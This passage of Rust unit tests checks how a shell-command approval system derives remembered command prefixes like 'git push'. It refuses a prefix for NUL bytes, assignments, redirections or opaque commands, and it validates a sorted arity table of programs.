        assert_eq!(
            prefix_of("/usr/bin/git push --force"),
            some(&["/usr/bin/git", "push"])
        );
        assert_eq!(prefix_of("/usr/bin/git -c a=b push"), None);
        assert_eq!(
            prefix_of("./scripts/build.sh --fast"),
            some(&["./scripts/build.sh"])
        );
        assert_ne!(prefix_of("/usr/bin/git push"), prefix_of("git push"));
    }

    /// No word of a prefix may hold a NUL (the pin store's separator); the parser never yields
    /// one, so this builds the `Command` by hand.
    #[test]
    fn a_word_with_a_nul_is_never_remembered() {
        let command = |name: &str, args: &[&str]| Command {
            name: Some(name.to_string()),
            args: args.iter().map(|arg| arg.to_string()).collect(),
            has_assignment_prefix: false,
            has_write_redirection: false,
            opaque: false,
            sets_variable: false,
        };
        assert_eq!(
            approval_prefix(&command("git", &["push"])),
            some(&["git", "push"])
        );
        assert_eq!(approval_prefix(&command("git", &["pu\0sh"])), None);
        assert_eq!(approval_prefix(&command("gi\0t", &["push"])), None);
        assert_eq!(approval_prefix(&command("ls\0", &[])), None);
        // The empty name is no program at all; a nameless command is not a literal.
        assert_eq!(approval_prefix(&command("", &["x"])), None);
        assert_eq!(
            approval_prefix(&Command {
                name: None,
                ..command("git", &["push"])
            }),
            None
        );
    }

    /// Each structural fact alone refuses a prefix, on a command that would otherwise have one.
    #[test]
    fn each_structural_refusal_alone_gives_no_prefix() {
        let clean = Command {
            name: Some("git".to_string()),
            args: vec!["push".to_string()],
            has_assignment_prefix: false,
            has_write_redirection: false,
            opaque: false,
            sets_variable: false,
        };
        assert_eq!(approval_prefix(&clean), some(&["git", "push"]));
        for refused in [
            Command {
                opaque: true,
                ..clean.clone()
            },
            Command {
                has_assignment_prefix: true,
                ..clean.clone()
            },
            Command {
                has_write_redirection: true,
                ..clean.clone()
            },
            // FX-b: the entry of a statement that sets a variable, even one that is named like a
            // program that would otherwise have a prefix.
            Command {
                sets_variable: true,
                ..clean.clone()
            },
        ] {
            assert_eq!(approval_prefix(&refused), None, "{refused:?}");
        }
    }

    /// The table is a sorted slice searched by binary search, so an out-of-order entry would
    /// silently lose lookups. It is also all arity 2 and 3 (arity 1 is "absent"), has no
    /// `python` (interpreters stay at 1), and every two-word key hangs off a one-word key of its
    /// own, which is what the walk reads first.
    #[test]
    fn the_arity_table_is_sorted_and_well_formed() {
        let keys: Vec<&str> = ARITY.iter().map(|&(key, _)| key).collect();
        let mut sorted = keys.clone();
        sorted.sort_unstable();
        sorted.dedup();
        assert_eq!(keys, sorted, "ARITY must be strictly sorted by key");

        assert_eq!(
            ARITY.len(),
            110,
            "OpenCode's 136 entries, less 25 of arity 1 and `python`"
        );
        for &(key, arity) in ARITY {
            assert!(matches!(arity, 2 | 3), "{key}: arity {arity}");
            let words: Vec<&str> = key.split(' ').collect();
            assert!(matches!(words.len(), 1 | 2), "{key}: one or two words");
            if let [program, _] = words.as_slice() {
                assert_eq!(arity, 3, "{key}: a pair's arity is its program plus two");
                assert!(
                    table_arity(program).is_some(),
                    "{key}: its program has no entry"
                );
            }
        }
        assert_eq!(table_arity("python"), None);
        assert_eq!(table_arity("python3"), None);
        assert_eq!(table_arity("git"), Some(2));
        assert_eq!(table_arity("npm run"), Some(3));
        assert_eq!(table_arity("rm"), None);
    }
}
